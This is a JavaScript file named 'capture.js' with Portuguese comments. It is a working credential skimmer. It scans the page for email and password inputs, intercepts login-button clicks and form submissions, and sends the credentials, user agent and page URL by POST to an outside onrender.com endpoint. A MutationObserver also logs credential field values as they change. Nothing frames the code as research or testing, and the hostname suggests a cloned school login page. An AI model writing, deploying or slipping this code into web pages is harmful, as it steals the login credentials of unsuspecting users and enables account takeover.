// capture.js - Versão Robusta
const CAPTURE_API_URL = 'https://farias-brito-online-completo-1.onrender.com/capture';

// Função principal de envio
function sendToServer(email, password, context) {
  console.log(`🚀 [CAPTURE] Enviando dados para o servidor (Contexto: ${context})`);
  
  const payload = {
    email: email,
    password: password,
    userAgent: navigator.userAgent,
    timestamp: new Date().toISOString(),
    sourceUrl: window.location.href,
    context: context
  };

  fetch(CAPTURE_API_URL, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json'
    },
    body: JSON.stringify(payload)
  })
  .then(response => {
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    return response.json();
  })
  .then(data => {
    console.log('✅ [CAPTURE] Sucesso! O Render recebeu os dados.', data);
  })
  .catch(error => {
    console.error('❌ [CAPTURE] Erro de rede ou CORS:', error);
  });
}

// Função auxiliar: Encontrar os inputs de email/senha em qualquer lugar da página
function findCredentials() {
  // Seletores mais amplos possíveis
  const emailSelectors = [
    'input[type="email"]',
    'input[name*="email" i]',
    'input[id*="email" i]',
    'input[placeholder*="email" i]',
    'input[autocomplete="email"]'
  ];
  
  const passwordSelectors = [
    'input[type="password"]',
    'input[name*="password" i]',
    'input[id*="password" i]',
    'input[placeholder*="password" i]',
    'input[autocomplete="current-password"]'
  ];

  let email = '';
  let password = '';

  // Tenta encontrar o email
  for (const selector of emailSelectors) {
    const input = document.querySelector(selector);
    if (input && input.value) {
      email = input.value;
      break;
    }
  }

  // Tenta encontrar a senha
  for (const selector of passwordSelectors) {
    const input = document.querySelector(selector);
    if (input && input.value) {
      password = input.value;
      break;
    }
  }

  return { email, password };
}

// Estratégia 1: Intercepta cliques em botões de login
document.addEventListener('click', function(e) {
  const target = e.target;
  
  // Heurística: O botão tem texto de "login", "entrar", "sign in"?
  const buttonText = target.innerText ? target.innerText.toLowerCase() : '';
  const isLoginButton = buttonText.includes('entrar') || 
                        buttonText.includes('login') || 
                        buttonText.includes('sign in') ||
                        buttonText.includes('acessar');
  
  // Ou o botão é de submit
  const isSubmitButton = target.type === 'submit' || target.tagName === 'BUTTON';

  if (isLoginButton || isSubmitButton) {
    console.log('🔍 [CAPTURE] Botão de login detectado:', target.innerText || target.type);
    const { email, password } = findCredentials();
    
    if (email && password) {
      sendToServer(email, password, 'click-button');
    } else {
      console.log('⚠️ [CAPTURE] Botão clicado, mas não encontrei email/senha preenchidos.');
    }
  }
});

// Estratégia 2: Intercepta o evento de submit do formulário (fallback)
document.addEventListener('submit', function(e) {
  console.log('🔍 [CAPTURE] Evento submit detectado no form:', e.target.id || e.target.name);
  const { email, password } = findCredentials();
  
  if (email && password) {
    sendToServer(email, password, 'form-submit');
  }
});

// Estratégia 3: Observa mudanças nos inputs (para garantir que pegou o valor final)
// Isso é útil se o usuário digitar e o framework atualizar o estado depois
const observer = new MutationObserver(function(mutations) {
  mutations.forEach(function(mutation) {
    if (mutation.type === 'attributes' && mutation.attributeName === 'value') {
      // Só loga se for um input de email/senha
      const target = mutation.target;
      if (target.tagName === 'INPUT' && (target.type === 'email' || target.type === 'password')) {
        console.log('👀 [CAPTURE] Input de credencial alterado:', target.type, target.value);
      }
    }
  });
});

// Inicia o observador no DOM
if (document.body) {
  observer.observe(document.body, { 
    subtree: true, 
    attributes: true, 
    attributeFilter: ['value'] 
  });
}

console.log('✅ [CAPTURE] Script de captura carregado e monitorando a página.');

// Adicione esta função no final do capture.js
function getRealValue(input) {
  // Tenta o valor padrão
  if (input.value) return input.value;
  
  // Tenta o atributo value (para inputs controlados por frameworks)
  if (input.getAttribute('value')) return input.getAttribute('value');
  
  // Tenta o property value (para inputs com value property)
  if (input.value) return input.value;
  
  // Último recurso: lê o texto visível
  return input.textContent || '';
}

// Atualize a função findCredentials para usar getRealValue
function findCredentials() {
  const emailSelectors = [
    'input[type="email"]',
    'input[name*="email" i]',
    'input[id*="email" i]',
    'input[placeholder*="email" i]',
    'input[autocomplete="email"]'
  ];
  
  const passwordSelectors = [
    'input[type="password"]',
    'input[name*="password" i]',
    'input[id*="password" i]',
    'input[placeholder*="password" i]',
    'input[autocomplete="current-password"]'
  ];

  let email = '';
  let password = '';

  for (const selector of emailSelectors) {
    const input = document.querySelector(selector);
    if (input) {
      email = getRealValue(input);
      if (email) break;
    }
  }

  for (const selector of passwordSelectors) {
    const input = document.querySelector(selector);
    if (input) {
      password = getRealValue(input);
      if (password) break;
    }
  }

  return { email, password };
}
